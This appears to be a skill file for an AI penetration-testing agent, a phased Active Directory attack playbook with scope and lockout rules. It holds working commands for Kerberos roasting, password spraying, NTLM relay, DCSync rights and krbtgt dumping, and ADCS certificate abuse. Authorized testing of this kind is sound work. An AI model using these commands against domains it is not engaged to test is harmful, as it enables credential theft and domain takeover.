---
name: active-directory
description: "Invoke this skill when the task is authorized testing of an Active Directory domain or its supporting services (DC, LDAP, Kerberos, SMB, DNS, ADCS): mapping the domain from an internal position, roasting Kerberos tickets, spraying with lockout awareness, relaying NTLM, abusing ACLs and certificate templates, and turning BloodHound output into a shortest attack path. This skill needs an internal-network engagement."
---

# Active Directory

Map an AD domain from an internal position, collect credentials without lockouts, escalate through Kerberos, relay, ACLs and ADCS, then prove one path to the engagement goal. The standing finding quality gates and the adversarial gate in your system prompt apply throughout: a path in BloodHound is a hypothesis until it is executed and its impact measured.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Enumeration, roasting and spraying against the engaged domain | Spraying outside the engagement, or past its lockout budget |
| Decrypting captured tickets or hashes | Dumping the credential store beyond the one account needed to prove a path |
| Executing one ACL, ADCS or relay path | Domain takeover, persistence, or adding your own domain admin unless in scope |
| Holding captured material for the report | Reusing it after the engagement, or against another system |

Write the domain, DC, test accounts and lockout policy down before the first spray. Confirm the lockout policy first: one careless spray can lock every user in the domain.

## Environment

- Standalone tools come from Kali and are installed only at runtime, so no tool is guaranteed: check each one before planning on it. Wordlists come from `/opt/wordlists` (upstream tiers need an operator fetch on the host), and `python3` is always present.
- `pip install` of third-party packages (impacket, bloodhound.py) is downloading code: it needs operator approval per third-party-code-review.
- Target traffic goes only to in-scope hosts through the egress proxy. The DC, LDAP, Kerberos, SMB and any relay listener host must be approved scope, and a listener binds only on the worker itself or an in-scope host.
- Use placeholders (`{domain}`, `{dc}`, `{user}`, `{pass}`, `{hash}`), never real hostnames or credentials, in the report.

## Phase checklists

### Phase 0: confirm the engagement

- [ ] Internal-network engagement confirmed; domain CIDR or hostnames in scope.
- [ ] Test accounts (or written permission for production ones), lockout policy, a relay target in scope if planned, and the goal written down: a low-priv user to Domain Admin, or a specific tier.

### Phase 1: unauthenticated enumeration

```bash
# DNS: locate DCs for the domain
nslookup -type=SRV _ldap._tcp.dc._msdcs.{domain}
# LDAP rootDSE, anonymous
ldapsearch -x -H ldap://{dc} -s base -b "" namingContexts defaultNamingContext
# Null session: users, groups, and the policy read BEFORE any spray
rpcclient -U '' -N {dc} -c 'enumdomusers' -c 'enumdomgroups' -c 'querydominfo'
netexec smb {dc} -u '' -p '' --pass-pol
# Hosts without SMB signing: the NTLM relay targets
netexec smb {cidr} --gen-relay-list no_signing.txt
```

- [ ] anonymous or null bind status, user/group/computer/share lists, and per-host signing status recorded (required kills relay there).

### Phase 2: authenticated low-priv enumeration

```bash
netexec ldap {dc} -u '{user}' -p '{pass}' --users --groups --shares -M maq
impacket-GetADUsers -all -dc-ip {dc} {domain}/{user}:'{pass}'
# AS-REP roastable (userAccountControl 0x400000, DONT_REQ_PREAUTH)
impacket-GetNPUsers {domain}/ -dc-ip {dc} -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# Kerberoastable SPNs
impacket-GetUserSPNs {domain}/{user}:'{pass}' -dc-ip {dc} -request -outputfile spn.txt
```

### Phase 3: crack offline

```bash
hashcat -m 18200 asrep.txt /opt/wordlists/rockyou.txt    # AS-REP
hashcat -m 13100 spn.txt   /opt/wordlists/rockyou.txt    # Kerberoast
hashcat -m 5600  ntlmv2.txt /opt/wordlists/rockyou.txt   # NetNTLMv2
# roasting is offline: no guess reaches the DC, so only online spraying can lock an account
```

### Phase 4: spray with lockout awareness

Compute the budget first: `max_attempts = threshold - 1`, one password per round, never reuse an account inside the observation window, wait the window out between rounds.

```bash
kerbrute passwordspray --dc {dc} -d {domain} users.txt 'Spring2026!'
netexec smb {dc} -u users.txt -p 'Spring2026!' --no-bruteforce   # one pair per line
```

Kerberos spray first: a pre-auth failure for a nonexistent user looks like a wrong password for a real one, so it also enumerates, without LDAP.

### Phase 5: NTLM relay

Preconditions: a victim initiates NTLM auth (SMB, HTTP, MSSQL, LLMNR/NBT-NS poisoning), signing is off on the relay target, and the victim is not the target's machine account (EPA and Tier restrictions also change this).

```bash
responder -I eth0 -rdwv
impacket-ntlmrelayx -tf no_signing.txt -smb2support -socks
proxychains netexec smb {target} -u '' -p '' --shares   # act as the victim once a session lands
impacket-ntlmrelayx -t ldap://{dc} --add-computer 'EVIL$' 'Passw0rd123!' --delegate-access
```

Poison only names inside scope: a poisoned name resolving to you for an out-of-scope host is scope escape.

### Phase 6: ACL abuse

```bash
impacket-pywerview -target {domain} -domain {domain} -dc-ip {dc} {user}:'{pass}'
impacket-changepasswd {domain}/{user}:'{pass}'@{dc} -altuser '{target}' -altpass '{pass2}' -newpass 'N3wPass!'
impacket-dacledit -action write -rights DCSync -principal '{user}' -target-dn 'dc=example,dc=corp' {domain}/{user}:'{pass}'
impacket-secretsdump -just-dc-user krbtgt {domain}/{user}:'{pass}'@{dc}
```

DCSync or a krbtgt extraction ends the read phase: record the evidence and stop, do not use the material further.

### Phase 7: ADCS (ESC1 to ESC8 summary)

- ESC1: requester-supplied subject plus a client-auth EKU, so any enrollee requests a cert as `Administrator`; ESC2 any-purpose EKU; ESC3 enrollment agent on behalf of another user.
- ESC4: write access to a template ACL, editable into ESC1; ESC5/ESC6 CA-level misconfig, `EDITF_ATTRIBUTESUBJECTALTNAME2`; ESC7 officer rights misused to issue; ESC8 NTLM relay to the CA's HTTP enrollment.

```bash
certipy find -u '{user}@{domain}' -p '{pass}' -dc-ip {dc} -vulnerable -stdout
certipy req  -u '{user}@{domain}' -p '{pass}' -ca '{CA}' -template '{Template}' -upn 'administrator@{domain}'
certipy auth -pfx administrator.pfx -dc-ip {dc}
impacket-ntlmrelayx -t http://{ca}/certsrv/certfnsh.asp --adcs --template '{Template}'
```

### Phase 8: BloodHound

```bash
bloodhound-python -u '{user}' -p '{pass}' -d {domain} -ns {dc} -c ALL   # install needs approval
jq '[.[].data[]? | select(.properties.enabled==true)] | length' users.json   # no neo4j: read the JSON
```

- Mark owned users, find the shortest path to Domain Admins, then run the cheapest edge (`ForceChangePassword`, `GenericAll` on a group, `Kerberoastable` plus crackable): each edge is a hypothesis until it runs.

## Tools

| ldapsearch, rpcclient, nslookup, enum4linux-ng | unauthenticated map | Kali, may be absent |
| netexec (nxc), impacket suite | auth enum, relay, secretsdump | Kali, may be absent |
| kerbrute, hashcat, john | spray and crack | Kali; lists in `/opt/wordlists` |
| responder, ntlmrelayx, certipy | relay, ADCS | Kali, may be absent |
| bloodhound-python | graph collection | pip, needs approval |
| python3 | fallback | always present |

### python3 fallback

When a tool is missing, do the minimum with the stdlib (anonymous LDAP rootDSE read):

```python
import socket
def ber(t, b):
    return bytes([t, len(b)]) + b if len(b) < 128 else bytes([t, 0x81, len(b)]) + b
search = ber(0x60, ber(0x02, b'\x01') + ber(0x04, b'') + ber(0x0a, b'\x01\x00\x00')
             + ber(0x02, b'\x00\x00\x00\x00') + ber(0x0b, b'') + ber(0x02, b'\x00')
             + ber(0x02, b'\x00') + ber(0x02, b'\x00'))
pkt = ber(0x30, ber(0x02, b'\x01') + search)
s = socket.create_connection(('{dc}', 389)); s.sendall(pkt)
print(s.recv(4096))
```

Cracking a captured AS-REP or Kerberoast hash needs full KRB5 crypto (AES-CTS, PBKDF2), which impacket has and the stdlib does not. Without it, keep the ticket and hash as evidence and state cracking was not possible here.

## Completion self-check

- [ ] domain, DC, users, groups, computers and policy documented.
- [ ] every roastable account tried offline before any online spray; the spray stayed inside the lockout budget.
- [ ] each escalation finding has a captured before/after proof (ACL, template, relay session log).
- [ ] captured material is stored in the work dir, the report uses placeholders, and nothing was used outside the engagement.
- [ ] no tool was assumed present: each one either ran or its absence is stated.
